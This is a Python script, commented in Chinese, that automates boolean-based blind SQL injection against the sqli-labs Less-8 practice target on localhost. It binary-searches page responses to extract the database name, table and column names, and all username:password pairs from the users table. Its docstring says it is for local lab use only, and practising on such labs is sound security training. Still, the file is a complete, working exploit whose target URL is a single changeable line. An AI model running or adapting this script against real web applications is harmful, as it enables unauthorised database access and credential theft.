#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""sqli-labs Less-8 布尔盲注脚本（仅用于本地靶场）

原理：页面对 "有结果" 显示 You are in...........，对 "无结果" 显示空白。
把 "猜一个字符" 写成 WHERE 条件里的真/假问题：
    1' and ascii(substr(database(),1,1))>100 --+
页面有 You are in 说明条件为真（ASCII > 100），空白说明为假。
每个字符用二分法问 7 次左右就能确定（32~126 共 95 个可打印字符）。

与 Less-5 脚本相比，注入模板、闭合方式完全相同（都是单引号盲注），只改了 BASE 地址。

运行：python3 Less-8-blind.py
"""
import time
import urllib.parse
import urllib.request

BASE = "http://localhost/sqli-labs/Less-8/?id="


def cond(expr):
    """发送 1' and (expr) --+，返回页面是否出现 You are in。"""
    payload = "1' and (%s) --+" % expr
    url = BASE + urllib.parse.quote(payload, safe="+")
    html = urllib.request.urlopen(url, timeout=15).read().decode("utf-8", "ignore")
    return "You are in" in html


def length_of(expr, max_len=1024):
    """二分猜 expr 的长度。"""
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi) // 2
        if cond("length((%s))>%d" % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def char_at(expr, pos):
    """二分猜 expr 第 pos 个字符的 ASCII 码（32~126）。"""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if cond("ascii(substr((%s),%d,1))>%d" % (expr, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def dump(expr):
    """先把整串长度问出来，再逐位问出每个字符。"""
    n = length_of(expr)
    out = "".join(char_at(expr, i) for i in range(1, n + 1))
    print("[%s]\n  -> %s" % (expr, out))
    return out


if __name__ == "__main__":
    t0 = time.time()
    dump("database()")
    dump("select group_concat(table_name) from information_schema.tables where table_schema=database()")
    dump("select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'")
    dump("select group_concat(username,0x3a,password) from users")
    print("elapsed %.1fs" % (time.time() - t0))
